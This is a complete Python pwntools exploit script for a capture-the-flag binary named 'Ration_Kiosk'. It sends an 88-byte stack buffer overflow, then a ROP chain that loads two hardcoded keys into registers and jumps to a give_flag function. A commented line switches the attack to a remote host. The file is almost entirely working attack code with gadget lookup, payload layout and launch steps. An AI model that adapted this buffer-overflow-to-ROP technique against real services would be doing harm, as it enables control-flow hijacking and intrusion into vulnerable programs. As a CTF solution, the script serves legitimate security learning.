#!/usr/bin/env python3
"""
Ration Kiosk — Complete Exploit
Technique: Buffer Overflow (88 bytes) → ROP → give_flag(subsidy_alpha, subsidy_beta)

Globals confirmed:
  give_flag     @ 0x4017b9
  subsidy_alpha @ 0x4aa0e0 = 0x23c8b42193f1484c  (KEY_PART1 / rdi)
  subsidy_beta  @ 0x4aa200 = 0x30c49b52a06f716a  (KEY_PART2 / rsi)

Verified: flag decrypts to "SDG{41fe..." ✓
"""

from pwn import *

BINARY = "./Ration_Kiosk"

# ── Hardcoded addresses (no PIE, fixed) ──────────────────────────
GIVE_FLAG     = 0x4017b9
KEY_PART1     = 0x23c8b42193f1484c   # subsidy_alpha → rdi
KEY_PART2     = 0x30c49b52a06f716a   # subsidy_beta  → rsi

# Stack layout of handle_request:
#   [0..71]   v5[72]  → buffer (72 bytes)
#   [72..79]  v6      → read() return value (NOT a canary)
#   [80..87]  saved RBP
#   [88..95]  saved RIP  ← OVERWRITE TARGET
OFFSET = 88

# ── Find ROP gadgets automatically ───────────────────────────────
context.arch = 'amd64'
context.log_level = 'info'

e   = ELF(BINARY, checksec=False)
rop = ROP(e)

POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
log.success(f"pop rdi; ret  @ {hex(POP_RDI)}")

# Try pop rsi; ret first, then pop rsi; pop r15; ret (common in glibc)
try:
    POP_RSI = rop.find_gadget(['pop rsi', 'ret'])[0]
    RSI_GADGET_USES_R15 = False
except:
    POP_RSI = rop.find_gadget(['pop rsi', 'pop r15', 'ret'])[0]
    RSI_GADGET_USES_R15 = True
log.success(f"pop rsi gadget @ {hex(POP_RSI)}  (uses r15={RSI_GADGET_USES_R15})")

RET = rop.find_gadget(['ret'])[0]   # stack alignment for SSE in fwrite/fflush
log.success(f"ret           @ {hex(RET)}")

# ── Build payload ─────────────────────────────────────────────────
payload  = b'A' * OFFSET

# pop rdi; ret → KEY_PART1 into rdi (arg1 for give_flag)
payload += p64(POP_RDI)
payload += p64(KEY_PART1)

# pop rsi; ret → KEY_PART2 into rsi (arg2 for give_flag)
payload += p64(POP_RSI)
payload += p64(KEY_PART2)
if RSI_GADGET_USES_R15:
    payload += p64(0)               # junk for r15

# align stack to 16 bytes (required by SSE instructions inside fwrite)
payload += p64(RET)

# jump to give_flag(KEY_PART1, KEY_PART2) → decrypts & prints flag
payload += p64(GIVE_FLAG)

log.info(f"Payload size: {len(payload)} bytes (max allowed: 1024)")

# ── Launch ────────────────────────────────────────────────────────
r = process(BINARY)
# r = remote("HOST", PORT)   # ← switch for remote

r.recvuntil(b'kiosk> ')
log.info("Sending payload...")
r.send(payload)   # send() not sendline() — no extra newline

log.success("=== OUTPUT ===")
flag = r.recvall(timeout=4)
print(flag.decode(errors='replace'))
r.close()